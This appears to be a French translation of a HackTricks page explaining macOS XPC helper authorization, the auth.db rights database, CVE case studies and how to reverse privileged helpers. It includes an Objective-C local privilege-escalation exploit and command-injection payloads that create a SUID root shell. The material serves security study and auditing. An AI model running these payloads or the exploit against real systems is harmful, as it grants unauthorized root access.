# <span class="translation-source-anchor" id="macos-xpc-authorization"></span>Autorisation XPC de macOS

{{#include ../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="xpc-authorization"></span>Autorisation XPC

Apple propose également une autre façon de vérifier si le processus qui se connecte a **l’autorisation d’appeler une méthode XPC exposée**.<sup>[[2]](#references)</sup>

Lorsqu’une application doit **exécuter des actions en tant qu’utilisateur privilégié**, au lieu de s’exécuter avec des privilèges élevés, elle installe généralement un HelperTool en tant que service XPC exécuté comme root, que l’application peut appeler pour effectuer ces actions. Toutefois, l’application qui appelle le service doit disposer d’une autorisation suffisante.

### <span class="translation-source-anchor" id="shouldacceptnewconnection-always-yes"></span>ShouldAcceptNewConnection renvoie toujours YES

Vous trouverez un exemple dans [EvenBetterAuthorizationSample](https://github.com/brenwell/EvenBetterAuthorizationSample). Dans `App/AppDelegate.m`, le code tente de se **connecter** au **HelperTool**. Et dans `HelperTool/HelperTool.m`, la fonction **`shouldAcceptNewConnection`** **ne vérifie pas** les exigences mentionnées précédemment. Elle renvoie toujours YES :<sup>[[1]](#references)</sup>

```objectivec
- (BOOL)listener:(NSXPCListener *)listener shouldAcceptNewConnection:(NSXPCConnection *)newConnection
    // Called by our XPC listener when a new connection comes in.  We configure the connection
    // with our protocol and ourselves as the main object.
{
    assert(listener == self.listener);
    #pragma unused(listener)
    assert(newConnection != nil);

    newConnection.exportedInterface = [NSXPCInterface interfaceWithProtocol:@protocol(HelperToolProtocol)];
    newConnection.exportedObject = self;
    [newConnection resume];

    return YES;
}
```

Pour en savoir plus sur la configuration correcte de cette vérification :


{{#ref}}
macos-xpc-connecting-process-check/
{{#endref}}

### <span class="translation-source-anchor" id="application-rights"></span>Droits de l’application

Cependant, une **autorisation est vérifiée lorsque l’on appelle une méthode de HelperTool**.

La fonction **`applicationDidFinishLaunching`** de `App/AppDelegate.m` crée une référence d’autorisation vide une fois l’application lancée. Cela devrait toujours fonctionner.\
Ensuite, elle tente **d’ajouter des droits** à cette référence d’autorisation en appelant `setupAuthorizationRights` :

```objectivec
- (void)applicationDidFinishLaunching:(NSNotification *)note
{
    [...]
    err = AuthorizationCreate(NULL, NULL, 0, &self->_authRef);
    if (err == errAuthorizationSuccess) {
        err = AuthorizationMakeExternalForm(self->_authRef, &extForm);
    }
    if (err == errAuthorizationSuccess) {
        self.authorization = [[NSData alloc] initWithBytes:&extForm length:sizeof(extForm)];
    }
    assert(err == errAuthorizationSuccess);

    // If we successfully connected to Authorization Services, add definitions for our default
    // rights (unless they're already in the database).

    if (self->_authRef) {
        [Common setupAuthorizationRights:self->_authRef];
    }

    [self.window makeKeyAndOrderFront:self];
}
```

La fonction `setupAuthorizationRights` de `Common/Common.m` enregistre les droits de l’application dans la base de données d’autorisation `/var/db/auth.db`. Remarquez qu’elle n’ajoute que les droits qui ne figurent pas encore dans la base de données :

```objectivec
+ (void)setupAuthorizationRights:(AuthorizationRef)authRef
    // See comment in header.
{
    assert(authRef != NULL);
    [Common enumerateRightsUsingBlock:^(NSString * authRightName, id authRightDefault, NSString * authRightDesc) {
        OSStatus    blockErr;

        // First get the right.  If we get back errAuthorizationDenied that means there's
        // no current definition, so we add our default one.

        blockErr = AuthorizationRightGet([authRightName UTF8String], NULL);
        if (blockErr == errAuthorizationDenied) {
            blockErr = AuthorizationRightSet(
                authRef,                                    // authRef
                [authRightName UTF8String],                 // rightName
                (__bridge CFTypeRef) authRightDefault,      // rightDefinition
                (__bridge CFStringRef) authRightDesc,       // descriptionKey
                NULL,                                       // bundle (NULL implies main bundle)
                CFSTR("Common")                             // localeTableName
            );
            assert(blockErr == errAuthorizationSuccess);
        } else {
            // A right already exists (err == noErr) or any other error occurs, we
            // assume that it has been set up in advance by the system administrator or
            // this is the second time we've run.  Either way, there's nothing more for
            // us to do.
        }
    }];
}
```

La fonction `enumerateRightsUsingBlock` est utilisée pour obtenir les autorisations des applications, définies dans `commandInfo` :

```objectivec
static NSString * kCommandKeyAuthRightName    = @"authRightName";
static NSString * kCommandKeyAuthRightDefault = @"authRightDefault";
static NSString * kCommandKeyAuthRightDesc    = @"authRightDescription";

+ (NSDictionary *)commandInfo
{
    static dispatch_once_t sOnceToken;
    static NSDictionary *  sCommandInfo;

    dispatch_once(&sOnceToken, ^{
        sCommandInfo = @{
            NSStringFromSelector(@selector(readLicenseKeyAuthorization:withReply:)) : @{
                kCommandKeyAuthRightName    : @"com.example.apple-samplecode.EBAS.readLicenseKey",
                kCommandKeyAuthRightDefault : @kAuthorizationRuleClassAllow,
                kCommandKeyAuthRightDesc    : NSLocalizedString(
                    @"EBAS is trying to read its license key.",
                    @"prompt shown when user is required to authorize to read the license key"
                )
            },
            NSStringFromSelector(@selector(writeLicenseKey:authorization:withReply:)) : @{
                kCommandKeyAuthRightName    : @"com.example.apple-samplecode.EBAS.writeLicenseKey",
                kCommandKeyAuthRightDefault : @kAuthorizationRuleAuthenticateAsAdmin,
                kCommandKeyAuthRightDesc    : NSLocalizedString(
                    @"EBAS is trying to write its license key.",
                    @"prompt shown when user is required to authorize to write the license key"
                )
            },
            NSStringFromSelector(@selector(bindToLowNumberPortAuthorization:withReply:)) : @{
                kCommandKeyAuthRightName    : @"com.example.apple-samplecode.EBAS.startWebService",
                kCommandKeyAuthRightDefault : @kAuthorizationRuleClassAllow,
                kCommandKeyAuthRightDesc    : NSLocalizedString(
                    @"EBAS is trying to start its web service.",
                    @"prompt shown when user is required to authorize to start the web service"
                )
            }
        };
    });
    return sCommandInfo;
}

+ (NSString *)authorizationRightForCommand:(SEL)command
    // See comment in header.
{
    return [self commandInfo][NSStringFromSelector(command)][kCommandKeyAuthRightName];
}

+ (void)enumerateRightsUsingBlock:(void (^)(NSString * authRightName, id authRightDefault, NSString * authRightDesc))block
    // Calls the supplied block with information about each known authorization right..
{
    [self.commandInfo enumerateKeysAndObjectsUsingBlock:^(id key, id obj, BOOL *stop) {
        #pragma unused(key)
        #pragma unused(stop)
        NSDictionary *  commandDict;
        NSString *      authRightName;
        id              authRightDefault;
        NSString *      authRightDesc;

        // If any of the following asserts fire it's likely that you've got a bug
        // in sCommandInfo.

        commandDict = (NSDictionary *) obj;
        assert([commandDict isKindOfClass:[NSDictionary class]]);

        authRightName = [commandDict objectForKey:kCommandKeyAuthRightName];
        assert([authRightName isKindOfClass:[NSString class]]);

        authRightDefault = [commandDict objectForKey:kCommandKeyAuthRightDefault];
        assert(authRightDefault != nil);

        authRightDesc = [commandDict objectForKey:kCommandKeyAuthRightDesc];
        assert([authRightDesc isKindOfClass:[NSString class]]);

        block(authRightName, authRightDefault, authRightDesc);
    }];
}
```

Cela signifie qu’à la fin de ce processus, les autorisations déclarées dans `commandInfo` seront enregistrées dans `/var/db/auth.db`. Pour **chaque méthode** qui **nécessite une authentification**, la base de données contient le **nom de l’autorisation** et **`kCommandKeyAuthRightDefault`**. Cette dernière **indique qui peut obtenir ce droit**.<sup>[[1]](#references)</sup>

Il existe différentes portées permettant d’indiquer qui peut accéder à un droit. Certaines sont définies dans [AuthorizationDB.h](https://github.com/aosm/Security/blob/master/Security/libsecurity_authorization/lib/AuthorizationDB.h) (vous pouvez [les consulter toutes ici](https://www.dssw.co.uk/reference/authorization-rights/)), mais, en résumé :<sup>[[9]](#references)[[10]](#references)</sup>

<table><thead><tr><th width="284.3333333333333">Nom</th><th width="165">Valeur</th><th>Description</th></tr></thead><tbody><tr><td><code>kAuthorizationRuleClassAllow</code></td><td><code>allow</code></td><td>N’importe qui</td></tr><tr><td><code>kAuthorizationRuleClassDeny</code></td><td><code>deny</code></td><td>Personne</td></tr><tr><td><code>kAuthorizationRuleIsAdmin</code></td><td><code>is-admin</code></td><td>L’utilisateur actuel doit être administrateur (membre du groupe des administrateurs)</td></tr><tr><td><code>kAuthorizationRuleAuthenticateAsSessionUser</code></td><td><code>authenticate-session-owner</code></td><td>Demander à l’utilisateur de s’authentifier.</td></tr><tr><td><code>kAuthorizationRuleAuthenticateAsAdmin</code></td><td><code>authenticate-admin</code></td><td>Demander à l’utilisateur de s’authentifier. Il doit être administrateur (membre du groupe des administrateurs)</td></tr><tr><td><code>kAuthorizationRightRule</code></td><td><code>rule</code></td><td>Spécifier les règles</td></tr><tr><td><code>kAuthorizationComment</code></td><td><code>comment</code></td><td>Ajouter des commentaires supplémentaires à droite</td></tr></tbody></table>

### <span class="translation-source-anchor" id="rights-verification"></span>Vérification des droits

Dans `HelperTool/HelperTool.m`, la fonction **`readLicenseKeyAuthorization`** vérifie si l’appelant est autorisé à **exécuter cette méthode** en appelant la fonction **`checkAuthorization`**. Cette fonction vérifie que les **authData** envoyées par le processus appelant ont un **format correct** , puis vérifie **ce qui est nécessaire pour obtenir le droit** d’appeler la méthode concernée. Si tout se passe bien, l’**`error` renvoyée sera `nil`** :

```objectivec
- (NSError *)checkAuthorization:(NSData *)authData command:(SEL)command
{
    [...]

    // First check that authData looks reasonable.

    error = nil;
    if ( (authData == nil) || ([authData length] != sizeof(AuthorizationExternalForm)) ) {
        error = [NSError errorWithDomain:NSOSStatusErrorDomain code:paramErr userInfo:nil];
    }

    // Create an authorization ref from that the external form data contained within.

    if (error == nil) {
        err = AuthorizationCreateFromExternalForm([authData bytes], &authRef);

        // Authorize the right associated with the command.

        if (err == errAuthorizationSuccess) {
            AuthorizationItem   oneRight = { NULL, 0, NULL, 0 };
            AuthorizationRights rights   = { 1, &oneRight };

            oneRight.name = [[Common authorizationRightForCommand:command] UTF8String];
            assert(oneRight.name != NULL);

            err = AuthorizationCopyRights(
                authRef,
                &rights,
                NULL,
                kAuthorizationFlagExtendRights | kAuthorizationFlagInteractionAllowed,
                NULL
            );
        }
        if (err != errAuthorizationSuccess) {
            error = [NSError errorWithDomain:NSOSStatusErrorDomain code:err userInfo:nil];
        }
    }

    if (authRef != NULL) {
        junk = AuthorizationFree(authRef, 0);
        assert(junk == errAuthorizationSuccess);
    }

    return error;
}
```

Pour **vérifier les conditions requises pour obtenir le droit** d’appeler cette méthode, `authorizationRightForCommand` vérifie l’objet **`commandInfo`** mentionné précédemment. Elle appelle ensuite **`AuthorizationCopyRights`** pour vérifier **si l’appelant dispose des droits** nécessaires pour invoquer la fonction (notez que les indicateurs autorisent l’interaction avec l’utilisateur).<sup>[[1]](#references)[[3]](#references)</sup>

Dans ce cas, pour appeler la fonction `readLicenseKeyAuthorization`, `kCommandKeyAuthRightDefault` est défini sur `@kAuthorizationRuleClassAllow`. Ainsi, **n’importe qui peut l’appeler**.

### <span class="translation-source-anchor" id="db-information"></span>Informations sur la base de données

Il a été mentionné que ces informations sont stockées dans `/var/db/auth.db`. Vous pouvez répertorier toutes les règles stockées avec :

```sql
sudo sqlite3 /var/db/auth.db
SELECT name FROM rules;
SELECT name FROM rules WHERE name LIKE '%safari%';
```

Ensuite, vous pouvez savoir qui peut accéder au droit avec :

```bash
security authorizationdb read com.apple.safaridriver.allow
```

### <span class="translation-source-anchor" id="permissive-rights"></span>Droits permissifs

Vous trouverez **toutes les configurations d’autorisation** [**ici**](https://www.dssw.co.uk/reference/authorization-rights/), mais les combinaisons qui ne nécessitent pas d’interaction avec l’utilisateur sont les suivantes :<sup>[[10]](#references)</sup>

1. **'authentifier-utilisateur' : 'faux'**
   - Il s’agit de la clé la plus directe. Si elle est définie sur `false`, cela signifie qu’un utilisateur n’a pas besoin de s’authentifier pour obtenir ce droit.
   - Elle s’utilise **en combinaison avec l’une des deux clés ci-dessous, ou pour indiquer un groupe** auquel l’utilisateur doit appartenir.
2. **'autoriser la racine' : 'vrai'**
   - Si un utilisateur agit en tant que superutilisateur (qui dispose de permissions élevées) et que cette clé est définie sur `true`, il pourrait obtenir ce droit sans authentification supplémentaire. Cependant, l’obtention du statut de superutilisateur nécessite généralement déjà une authentification ; il ne s’agit donc pas d’un scénario « sans authentification » pour la plupart des utilisateurs.
3. **'propriétaire-de-session' : 'vrai'**
   - Si cette clé est définie sur `true`, le propriétaire de la session (l’utilisateur actuellement connecté) obtient automatiquement ce droit. Cela peut éviter une authentification supplémentaire si l’utilisateur est déjà connecté.
4. **'shared' : 'true'**
   - Cette clé n’accorde pas de droits sans authentification. En revanche, si elle est définie sur `true`, cela signifie qu’une fois le droit authentifié, il peut être partagé entre plusieurs processus sans que chacun ait besoin de s’authentifier à nouveau. Toutefois, l’octroi initial du droit nécessiterait toujours une authentification, sauf si cette clé est combinée à d’autres, comme `'authenticate-user': 'false'`.

Vous pouvez [**utiliser ce script**](https://gist.github.com/carlospolop/96ecb9e385a4667b9e40b24e878652f9) pour obtenir les droits intéressants :

```bash
Rights with 'authenticate-user': 'false':
is-admin (admin), is-admin-nonshared (admin), is-appstore (_appstore), is-developer (_developer), is-lpadmin (_lpadmin), is-root (run as root), is-session-owner (session owner), is-webdeveloper (_webdeveloper), system-identity-write-self (session owner), system-install-iap-software (run as root), system-install-software-iap (run as root)

Rights with 'allow-root': 'true':
com-apple-aosnotification-findmymac-remove, com-apple-diskmanagement-reservekek, com-apple-openscripting-additions-send, com-apple-reportpanic-fixright, com-apple-servicemanagement-blesshelper, com-apple-xtype-fontmover-install, com-apple-xtype-fontmover-remove, com-apple-dt-instruments-process-analysis, com-apple-dt-instruments-process-kill, com-apple-pcastagentconfigd-wildcard, com-apple-trust-settings-admin, com-apple-wifivelocity, com-apple-wireless-diagnostics, is-root, system-install-iap-software, system-install-software, system-install-software-iap, system-preferences, system-preferences-accounts, system-preferences-datetime, system-preferences-energysaver, system-preferences-network, system-preferences-printing, system-preferences-security, system-preferences-sharing, system-preferences-softwareupdate, system-preferences-startupdisk, system-preferences-timemachine, system-print-operator, system-privilege-admin, system-services-networkextension-filtering, system-services-networkextension-vpn, system-services-systemconfiguration-network, system-sharepoints-wildcard

Rights with 'session-owner': 'true':
authenticate-session-owner, authenticate-session-owner-or-admin, authenticate-session-user, com-apple-safari-allow-apple-events-to-run-javascript, com-apple-safari-allow-javascript-in-smart-search-field, com-apple-safari-allow-unsigned-app-extensions, com-apple-safari-install-ephemeral-extensions, com-apple-safari-show-credit-card-numbers, com-apple-safari-show-passwords, com-apple-icloud-passwordreset, com-apple-icloud-passwordreset, is-session-owner, system-identity-write-self, use-login-window-ui
```

### <span class="translation-source-anchor" id="authorization-bypass-case-studies"></span>Études de cas de contournement de l’autorisation

- **CVE-2025-65842 – Acustica Audio Aquarius HelperTool** : le service Mach privilégié `com.acustica.HelperTool` accepte toutes les connexions et sa routine `checkAuthorization:` appelle `AuthorizationCopyRights(NULL, …)`, ce qui permet à n’importe quel blob de 32 octets de passer. `executeCommand:authorization:withReply:` transmet ensuite à `NSTask`, avec les privilèges du superutilisateur, des chaînes séparées par des virgules contrôlées par un attaquant, permettant des charges utiles telles que :

```bash
"/bin/sh,-c,cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash"
```

créer facilement un shell SUID root. Plus de détails dans [cet article](https://almightysec.com/helpertool-xpc-service-local-privilege-escalation/).<sup>[[6]](#references)</sup>
- **CVE-2025-55076 – InstallationHelper de Plugin Alliance** : l’écouteur renvoie toujours YES et le même schéma avec `AuthorizationCopyRights` NULL apparaît dans `checkAuthorization:`. La méthode `exchangeAppWithReply:` concatène deux fois les entrées de l’attaquant dans une chaîne `system()`, donc l’injection de métacaractères shell dans `appPath` (par ex. `"/Applications/Test.app";chmod 4755 /tmp/rootbash;`) permet d’exécuter du code en tant que root via le service Mach `com.plugin-alliance.pa-installationhelper`. Plus d’informations [ici](https://almightysec.com/Plugin-Alliance-HelperTool-XPC-Service-Local-Privilege-Escalation/).<sup>[[7]](#references)</sup>
- **CVE-2024-4395 – Assistant de Jamf Compliance Editor** : l’exécution d’un audit dépose `/Library/LaunchDaemons/com.jamf.complianceeditor.helper.plist`, expose le service Mach `com.jamf.complianceeditor.helper`, et exporte `-executeScriptAt:arguments:then:` sans vérifier l’`AuthorizationExternalForm` ni la signature de code de l’appelant. Un exploit trivial crée une référence vide avec `AuthorizationCreate`, se connecte avec `[[NSXPCConnection alloc] initWithMachServiceName:options:NSXPCConnectionPrivileged]`, puis invoque la méthode pour exécuter des binaires arbitraires en tant que root. Notes complètes de rétro-ingénierie (avec PoC) dans [l’article de Mykola Grymalyuk](https://khronokernel.com/macos/2024/05/01/CVE-2024-4395.html).<sup>[[4]](#references)</sup>
- **CVE-2025-25251 – Assistant de FortiClient pour Mac** : FortiClient pour Mac 7.0.0–7.0.14, 7.2.0–7.2.8 et 7.4.0–7.4.2 acceptait des messages XPC forgés qui atteignaient un assistant privilégié dépourvu de contrôles d’autorisation. Comme l’assistant faisait confiance à sa propre `AuthorizationRef` privilégiée, tout utilisateur local capable d’envoyer des messages au service pouvait le contraindre à exécuter des modifications de configuration ou des commandes arbitraires en tant que root. Détails dans [le résumé de l’avis de SentinelOne](https://www.sentinelone.com/vulnerability-database/cve-2025-25251/).<sup>[[5]](#references)</sup>

#### <span class="translation-source-anchor" id="rapid-triage-tips"></span>Conseils de triage rapide

- Lorsqu’une application fournit à la fois une interface graphique et un assistant, comparez leurs exigences de code et vérifiez si `shouldAcceptNewConnection` verrouille l’écouteur avec `-setCodeSigningRequirement:` (ou valide `SecCodeCopySigningInformation`). L’absence de vérifications conduit souvent à des situations de type CWE-863, comme dans le cas de Jamf. Voici un aperçu rapide :

```bash
codesign --display --requirements - /Applications/Jamf\ Compliance\ Editor.app
```

- Comparez ce que l’assistant *pense* autoriser à ce que le client lui fournit. En rétro-ingénierie, arrêtez-vous sur `AuthorizationCopyRights` et vérifiez que l’`AuthorizationRef` provient de `AuthorizationCreateFromExternalForm` (fourni par le client), plutôt que du propre contexte privilégié de l’assistant ; sinon, vous avez probablement trouvé un schéma CWE-863 similaire aux cas ci-dessus.

## <span class="translation-source-anchor" id="reversing-authorization"></span>Rétro-ingénierie de l’autorisation

### <span class="translation-source-anchor" id="checking-if-evenbetterauthorization-is-used"></span>Vérifier si EvenBetterAuthorization est utilisé

Si vous trouvez la fonction : **`[HelperTool checkAuthorization:command:]`** , le processus utilise probablement le schéma d’autorisation mentionné précédemment :

<figure><img src="../../../../../images/image (42).png" alt=""><figcaption></figcaption></figure>

Si cette fonction appelle des API telles que `AuthorizationCreateFromExternalForm`, `authorizationRightForCommand`, `AuthorizationCopyRights` et `AuthorizationFree`, elle utilise le modèle [**EvenBetterAuthorizationSample**](https://github.com/brenwell/EvenBetterAuthorizationSample/blob/e1052a1855d3a5e56db71df5f04e790bfd4389c4/HelperTool/HelperTool.m#L101-L154).

Vérifiez **`/var/db/auth.db`** pour voir s’il est possible d’obtenir l’autorisation d’appeler une action privilégiée sans interaction de l’utilisateur.

### <span class="translation-source-anchor" id="protocol-communication"></span>Communication du protocole

Ensuite, vous devez trouver le schéma du protocole afin de pouvoir établir une communication avec le service XPC.

La fonction **`shouldAcceptNewConnection`** indique le protocole exporté :

<figure><img src="../../../../../images/image (44).png" alt=""><figcaption></figcaption></figure>

Dans ce cas, nous avons la même chose que dans EvenBetterAuthorizationSample ; [**consultez cette ligne**](https://github.com/brenwell/EvenBetterAuthorizationSample/blob/e1052a1855d3a5e56db71df5f04e790bfd4389c4/HelperTool/HelperTool.m#L94).

En connaissant le nom du protocole utilisé, il est possible de **vider sa définition d’en-tête** avec :

```bash
class-dump /Library/PrivilegedHelperTools/com.example.HelperTool

[...]
@protocol HelperToolProtocol
- (void)overrideProxySystemWithAuthorization:(NSData *)arg1 setting:(NSDictionary *)arg2 reply:(void (^)(NSError *))arg3;
- (void)revertProxySystemWithAuthorization:(NSData *)arg1 restore:(BOOL)arg2 reply:(void (^)(NSError *))arg3;
- (void)legacySetProxySystemPreferencesWithAuthorization:(NSData *)arg1 enabled:(BOOL)arg2 host:(NSString *)arg3 port:(NSString *)arg4 reply:(void (^)(NSError *, BOOL))arg5;
- (void)getVersionWithReply:(void (^)(NSString *))arg1;
- (void)connectWithEndpointReply:(void (^)(NSXPCListenerEndpoint *))arg1;
@end
[...]
```

Enfin, il nous suffit de connaître le **nom du service Mach exposé** pour établir une communication avec lui. Il existe plusieurs façons de le trouver :

- Dans **`[HelperTool init]`** , où l’on voit le service Mach utilisé :

<figure><img src="../../../../../images/image (41).png" alt=""><figcaption></figcaption></figure>

- Dans le plist launchd :

```xml
cat /Library/LaunchDaemons/com.example.HelperTool.plist

[...]

	<key>MachServices</key>
	<dict>
		<key>com.example.HelperTool</key>
		<true/>
	</dict>
[...]
```

### <span class="translation-source-anchor" id="exploit-example"></span>Exemple d’exploitation

Dans cet exemple, on crée :

- La définition du protocole et de ses fonctions
- Une autorisation vide à utiliser pour demander l’accès
- Une connexion au service XPC
- Un appel à la fonction si la connexion a réussi

```objectivec
// gcc -framework Foundation -framework Security expl.m -o expl

#import <Foundation/Foundation.h>
#import <Security/Security.h>

// Define a unique service name for the XPC helper
static NSString* XPCServiceName = @"com.example.XPCHelper";

// Define the protocol for the helper tool
@protocol XPCHelperProtocol
- (void)applyProxyConfigWithAuthorization:(NSData *)authData settings:(NSDictionary *)settings reply:(void (^)(NSError *))callback;
- (void)resetProxyConfigWithAuthorization:(NSData *)authData restoreDefault:(BOOL)shouldRestore reply:(void (^)(NSError *))callback;
- (void)legacyConfigureProxyWithAuthorization:(NSData *)authData enabled:(BOOL)isEnabled host:(NSString *)hostAddress port:(NSString *)portNumber reply:(void (^)(NSError *, BOOL))callback;
- (void)fetchVersionWithReply:(void (^)(NSString *))callback;
- (void)establishConnectionWithReply:(void (^)(NSXPCListenerEndpoint *))callback;
@end

int main(void) {
    NSData *authData;
    OSStatus status;
    AuthorizationExternalForm authForm;
    AuthorizationRef authReference = {0};
    NSString *proxyAddress = @"127.0.0.1";
    NSString *proxyPort = @"4444";
    Boolean isProxyEnabled = true;

    // Create an empty authorization reference
    status = AuthorizationCreate(NULL, kAuthorizationEmptyEnvironment, kAuthorizationFlagDefaults, &authReference);
    const char* errorMsg = CFStringGetCStringPtr(SecCopyErrorMessageString(status, nil), kCFStringEncodingMacRoman);
    NSLog(@"OSStatus: %s", errorMsg);

    // Convert the authorization reference to an external form
    if (status == errAuthorizationSuccess) {
        status = AuthorizationMakeExternalForm(authReference, &authForm);
        errorMsg = CFStringGetCStringPtr(SecCopyErrorMessageString(status, nil), kCFStringEncodingMacRoman);
        NSLog(@"OSStatus: %s", errorMsg);
    }

    // Convert the external form to NSData for transmission
    if (status == errAuthorizationSuccess) {
        authData = [[NSData alloc] initWithBytes:&authForm length:sizeof(authForm)];
        errorMsg = CFStringGetCStringPtr(SecCopyErrorMessageString(status, nil), kCFStringEncodingMacRoman);
        NSLog(@"OSStatus: %s", errorMsg);
    }

    // Ensure the authorization was successful
    assert(status == errAuthorizationSuccess);

    // Establish an XPC connection
    NSString *serviceName = XPCServiceName;
    NSXPCConnection *xpcConnection = [[NSXPCConnection alloc] initWithMachServiceName:serviceName options:0x1000];
    NSXPCInterface *xpcInterface = [NSXPCInterface interfaceWithProtocol:@protocol(XPCHelperProtocol)];
    [xpcConnection setRemoteObjectInterface:xpcInterface];
    [xpcConnection resume];

    // Handle errors for the XPC connection
    id remoteProxy = [xpcConnection remoteObjectProxyWithErrorHandler:^(NSError *error) {
        NSLog(@"[-] Connection error");
        NSLog(@"[-] Error: %@", error);
    }];

    // Log the remote proxy and connection objects
    NSLog(@"Remote Proxy: %@", remoteProxy);
    NSLog(@"XPC Connection: %@", xpcConnection);

    // Use the legacy method to configure the proxy
    [remoteProxy legacyConfigureProxyWithAuthorization:authData enabled:isProxyEnabled host:proxyAddress port:proxyPort reply:^(NSError *error, BOOL success) {
        NSLog(@"Response: %@", error);
    }];

    // Allow some time for the operation to complete
    [NSThread sleepForTimeInterval:10.0f];

    NSLog(@"Finished!");
}
```

## <span class="translation-source-anchor" id="other-xpc-privilege-helpers-abused"></span>Autres assistants de privilèges XPC exploités

- [https://blog.securelayer7.net/applied-endpointsecurity-framework-previlege-escalation/?utm_source=pocket_shared](https://blog.securelayer7.net/applied-endpointsecurity-framework-previlege-escalation/?utm_source=pocket_shared)<sup>[[8]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Développeur Apple — Exemple EvenBetterAuthorizationSample](https://developer.apple.com/library/archive/samplecode/EvenBetterAuthorizationSample/Introduction/Intro.html) ([miroir sur GitHub](https://github.com/brenwell/EvenBetterAuthorizationSample))
- [2] [Développeur Apple — Services d’autorisation](https://developer.apple.com/documentation/security/authorization-services)
- [3] [Développeur Apple — `AuthorizationCopyRights`](https://developer.apple.com/documentation/security/authorizationcopyrights(_:_:_:_:_:))
- [4] [CVE-2024-4395 : élévation de privilèges dans Jamf Compliance Editor](https://khronokernel.com/macos/2024/05/01/CVE-2024-4395.html)
- [5] [CVE-2025-25251 : faille d’élévation de privilèges dans FortiClient Mac](https://www.sentinelone.com/vulnerability-database/cve-2025-25251/)
- [6] [CVE-2025-65842 – élévation locale de privilèges via le service XPC HelperTool d’Acustica Audio dans Aquarius Desktop sur macOS](https://almightysec.com/helpertool-xpc-service-local-privilege-escalation/)
- [7] [CVE-2025-55076 – élévation locale de privilèges via le service XPC InstallationHelper de Plugin Alliance](https://almightysec.com/Plugin-Alliance-HelperTool-XPC-Service-Local-Privilege-Escalation/)
- [8] [CVE-2019-8805 : élévation de privilèges dans le framework EndpointSecurity d’Apple (SecureLayer7)](https://blog.securelayer7.net/applied-endpointsecurity-framework-previlege-escalation/?utm_source=pocket_shared)
- [9] [Open source Apple — AuthorizationDB.h](https://github.com/aosm/Security/blob/master/Security/libsecurity_authorization/lib/AuthorizationDB.h)
- [10] [Référence des droits d’autorisation (dssw.co.uk)](https://www.dssw.co.uk/reference/authorization-rights/)

{{#include ../../../../../banners/hacktricks-training.md}}
